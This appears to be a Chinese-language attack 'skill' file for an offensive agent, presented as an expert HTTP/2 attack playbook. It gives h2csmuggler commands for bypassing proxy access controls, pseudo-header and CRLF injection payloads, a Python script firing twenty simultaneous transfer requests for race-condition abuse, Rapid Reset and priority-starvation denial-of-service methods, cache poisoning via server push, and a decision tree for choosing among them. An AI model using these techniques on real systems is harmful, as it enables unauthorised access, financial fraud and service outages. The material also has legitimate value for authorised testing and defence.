---
name: http2-specific-attacks
description: >-
  HTTP/2 协议攻击——目标支持 HTTP/2 且需利用二进制分帧时用。
category: web
layer: technique
tags: [technique, web, http2, specific]
---

# 技能：HTTP/2 专项攻击 —— 专家攻击剧本

> **加载判据**：超越基础请求走私的 HTTP/2 协议层攻击技术。

## 1. HTTP/2 攻击面概览

| 特性 | 攻击面 |
|---|---|
| 二进制分帧 | 帧级操纵、解析器差异 |
| HPACK 压缩 | 压缩预言机（CRIME/BREACH）、表投毒 |
| 多路复用 | 单包竞态条件、RST_STREAM 洪水 |
| 服务端推送 | 通过非请求推送进行缓存投毒 |
| 伪首部（`:method`/`:path`/`:authority`/`:scheme`） | 注入、请求拆分、路径不一致 |
## 2. h2c（HTTP/2 明文）走私

### 2.1 概念

h2c 是不带 TLS 的 HTTP/2，通过 HTTP/1.1 的 `Upgrade` 机制协商。许多反向代理在不理解 `Upgrade: h2c` 的情况下直接转发该首部，使攻击者能够绕过代理层的访问控制。

```
Client ──[Upgrade: h2c]──> Reverse Proxy ──[盲目转发]──> Backend
                                                                    │
                                                            后端说 H2
                                                            代理对
                                                            H2 会话一无所知
```

### 2.2 攻击流程

```
1. 客户端发送带有以下内容的 HTTP/1.1 请求：
   GET / HTTP/1.1
   Host: target.com
   Upgrade: h2c
   HTTP2-Settings: <base64 H2 settings>
   Connection: Upgrade, HTTP2-Settings

2. 代理转发请求（不理解 h2c）
3. 后端响应：HTTP/1.1 101 Switching Protocols
4. 此时客户端与后端之间的连接变为 HTTP/2
5. 代理变成 TCP 隧道 —— 无法检查/过滤 H2 帧
6. 客户端直接向后端发送 H2 请求，绕过代理规则
```

### 2.3 你可以绕过什么

```
✓ 基于路径的访问控制（代理处拦截 /admin → 通过 h2c 可访问）
✓ WAF 规则（代理侧 WAF 无法检查 H2 二进制帧）
✓ 速率限制（代理层限流被绕过）
✓ 认证（代理强制的认证首部）
✓ IP 限制（代理校验源 IP，但 h2c 隧道绕过）
```

### 2.4 工具：h2csmuggler

```bash
# 安装
git clone https://github.com/BishopFox/h2csmuggler
cd h2csmuggler
pip3 install h2

# 基本走私 —— 绕过代理限制访问 /admin
python3 h2csmuggler.py -x https://target.com/ --test

# 走私特定路径
python3 h2csmuggler.py -x https://target.com/ -X GET -p /admin/users

# 带自定义首部
python3 h2csmuggler.py -x https://target.com/ -X GET -p /admin \
    -H "Authorization: Bearer token123"
```

### 2.5 检测

```bash
# 检查后端是否支持 h2c 升级
curl -v --http1.1 https://target.com/ \
    -H "Upgrade: h2c" \
    -H "HTTP2-Settings: AAMAAABkAAQCAAAAAAIAAAAA" \
    -H "Connection: Upgrade, HTTP2-Settings"

# 101 Switching Protocols → 支持 h2c
# 200/400/其他 → 不支持 h2c 或代理阻止升级
```## 3. 伪首部注入

### 3.1 HTTP/2 伪首部

HTTP/2 用伪首部（以 `:` 开头）取代请求行：

| 伪首部 | HTTP/1.1 对应项 | 示例 |
|---|---|---|
| `:method` | 请求方法 | `GET`, `POST` |
| `:path` | 请求 URI | `/api/users` |
| `:authority` | Host 首部 | `target.com` |
| `:scheme` | 协议 | `https` |

### 3.2 代理与后端的路径不一致

```
场景：代理基于 :path 路由，后端使用不同的解析方式

H2 请求：
  :method: GET
  :path: /public/../admin/users
  :authority: target.com

代理看到：/public/../admin/users → 匹配 /public/* 规则 → 允许
后端规范化：/admin/users → 提供 admin 内容
```

### 3.3 重复伪首部注入

HTTP/2 规范禁止重复伪首部，但实现各有差异：

```
:method: GET
:path: /public
:path: /admin       ← 重复，规范禁止
:authority: target.com

代理可能使用第一个 :path (/public) 进行路由
后端可能使用最后一个 :path (/admin) 提供内容
```

### 3.4 Authority 与 Host 不一致

```
:authority: public.target.com    ← 代理基于此路由
host: admin.internal.target.com  ← 后端可能优先使用 Host 首部

结果：代理路由到 public vhost，后端提供 admin vhost
```

### 3.5 Scheme 操纵

```
:scheme: https
:path: /api/internal
:authority: target.com

如果后端信任 :scheme 来判断请求是否为"内部"：
  :scheme: https → "外部" → 受限
  :scheme: http  → "内部" → 无限制访问
```## 4. HPACK 压缩攻击

### 4.1 HTTP/2 上的 CRIME/BREACH

```
原理：HPACK 压缩首部。如果攻击者控制首部的一部分，且某个秘密
存在于同一压缩上下文中，匹配的猜测 → 更小的帧 → 形成预言机。

限制：HPACK 使用静态+动态表（而非原始 DEFLATE），表按连接隔离，
需要在同一连接上发送大量请求。比原始 CRIME 更难。
```

### 4.2 首部表投毒

```
HPACK 动态表在同一连接上跨请求存储最近的首部。
1. 攻击者发送 X-Custom: malicious-value → 被加入动态表
2. 后续请求可能引用该条目
3. 如果 CDN/代理池化连接 → 攻击者与受害者共享表 → 跨请求泄露
```## 5. 流复用滥用

### 5.1 单包攻击（竞态条件）

HTTP/2 复用允许在单个 TCP 包中发送多个请求，实现真正的服务端同时处理：

```
传统竞态条件：发送 N 个请求 → 网络抖动 → 时序不一致
H2 单包：将 N 个请求打包进一个 TCP 段 → 全部同时到达

                    ┌─ Stream 1: POST /transfer (amount=1000)
单个 TCP 包 ────────├─ Stream 3: POST /transfer (amount=1000)
                    ├─ Stream 5: POST /transfer (amount=1000)
                    └─ Stream 7: POST /transfer (amount=1000)
                    
全部 4 个请求在同一个纳秒窗口内被处理
```

```python
# 使用 h2 库 —— 准备所有请求，在单次写入中发送
import h2.connection, h2.config, socket, ssl

ctx = ssl.create_default_context()
ctx.set_alpn_protocols(["h2"])
sock = ctx.wrap_socket(socket.create_connection((host, 443)), server_hostname=host)

conn = h2.connection.H2Connection(config=h2.config.H2Configuration(client_side=True))
conn.initiate_connection()
sock.sendall(conn.data_to_send())

for i in range(20):
    sid = conn.get_next_available_stream_id()
    conn.send_headers(
        sid, [(":method", "POST"), (":path", path), (":authority", host), (":scheme", "https")]
    )
    conn.send_data(sid, b"amount=1000", end_stream=True)

sock.sendall(conn.data_to_send())  # 所有帧都在单个 TCP 包中
```

### 5.2 RST_STREAM 洪水（CVE-2023-44487 "Rapid Reset"）

```
攻击：HEADERS（打开流）→ RST_STREAM（取消）→ 每秒重复数千次
服务端处理每次打开/关闭，但客户端不等待响应
放大效应：客户端资源极少 → 服务端 CPU 被大量消耗
```

### 5.3 PRIORITY 操纵

```
在攻击者的流上设置 exclusive=true + weight=256 → 饿死其他用户的请求
```## 6. HTTP/2 → HTTP/1.1 降级问题

### 6.1 通过二进制格式进行首部注入

H2 首部值是二进制的 —— `\r\n` 在值中是合法数据。当代理降级为 H1 时，首部值中的 `\r\n` 变成实际换行 → 首部注入。

```
H2: X-Custom: "value\r\nInjected: evil"  → 二进制，合法
H1: X-Custom: value                      → 换行
    Injected: evil                        → 新首部！
```

### 6.2 Transfer-Encoding 走私

H2 规范禁止 `transfer-encoding`，但某些代理在降级时将其透传 → 后端处理分块编码 → H2.TE 走私。见 `../request-smuggling/H2_SMUGGLING_VARIANTS.md`。

### 6.3 Content-Length 不一致

H2 使用帧长度（不需要 CL）。如果代理在降级时生成 CL，而攻击者也发送了 CL 首部 → 长度冲突 → 请求走私。

### 6.4 首部名称大小写

H2 要求小写。发送 `Transfer-Encoding`（大写）是无效的 H2，但某些代理会透传 → 在后端成为合法的 H1 首部。
## 7. 服务端推送缓存投毒

```
攻击：触发对 /static/app.js 的服务端推送，内容为攻击者可控
  → PUSH_PROMISE 帧推送恶意响应
  → 浏览器/CDN 在合法 URL 下缓存中毒内容
  → 所有后续加载都提供攻击者的内容

缓解：大多数现代浏览器/CDN 限制或禁用服务端推送
```## 8. 决策树

```
目标支持 HTTP/2？
│
├── 是
│   ├── 代理是否支持 h2c 升级？
│   │   ├── 是 → h2c 走私（第 2 节）
│   │   │   └── 绕过代理规则访问受限路径
│   │   └── 否 → 继续
│   │
│   ├── 代理与后端之间是否有 H2→H1 降级？
│   │   ├── 是 → 通过二进制格式进行首部注入（第 6.1 节）
│   │   │   ├── TE 首部透传？→ H2.TE 走私（第 6.2 节）
│   │   │   ├── CL 不一致？→ H2.CL 走私（第 6.3 节）
│   │   │   └── 见 ../request-smuggling/H2_SMUGGLING_VARIANTS.md
│   │   └── 否（端到端 H2）→ 继续
│   │
│   ├── 需要竞态条件？
│   │   ├── 是 → 通过复用进行单包攻击（第 5.1 节）
│   │   │   └── 将 N 个请求打包进一个 TCP 段
│   │   └── 否 → 继续
│   │
│   ├── 伪首部操纵是否可行？
│   │   ├── :path 不一致 → 路径混淆（第 3.2 节）
│   │   ├── :authority 与 Host → vhost 混淆（第 3.4 节）
│   │   └── :scheme 操纵 → 访问控制绕过（第 3.5 节）
│   │
│   ├── 服务端推送是否启用？
│   │   ├── 是 → 通过推送进行缓存投毒（第 7 节）
│   │   └── 否 → 继续
│   │
│   └── 目标是 DoS？
│       ├── RST_STREAM 快速重置（第 5.2 节）
│       └── PRIORITY 饿死（第 5.3 节）
│
└── 否（仅 HTTP/1.1）
    └── 见 ../request-smuggling/SKILL.md 了解 H1 专项技术
```## 9. 工具参考

| 工具 | 用途 |
|---|---|
| **h2csmuggler** | h2c 升级走私（github.com/BishopFox/h2csmuggler） |
| **http2smugl** | H2 专项去同步测试（github.com/neex/http2smugl） |
| **h2 (Python)** | 用于构造帧的 HTTP/2 协议库（github.com/python-hyper/h2） |
| **nghttp2** | H2 客户端/服务端工具（nghttp2.org） |
| **Burp HTTP Request Smuggler** | 自动化变体扫描 |
| **curl --http2** | 快速 H2 探测（内置） |
## 10. 快速参考

```bash
# h2c 探测
curl -v --http1.1 https://target.com/ -H "Upgrade: h2c" -H "Connection: Upgrade, HTTP2-Settings" -H "HTTP2-Settings: AAMAAABkAAQCAAAAAAIAAAAA"

# H2 支持检查
curl -v --http2 https://target.com/ 2>&1 | grep "ALPN"
```
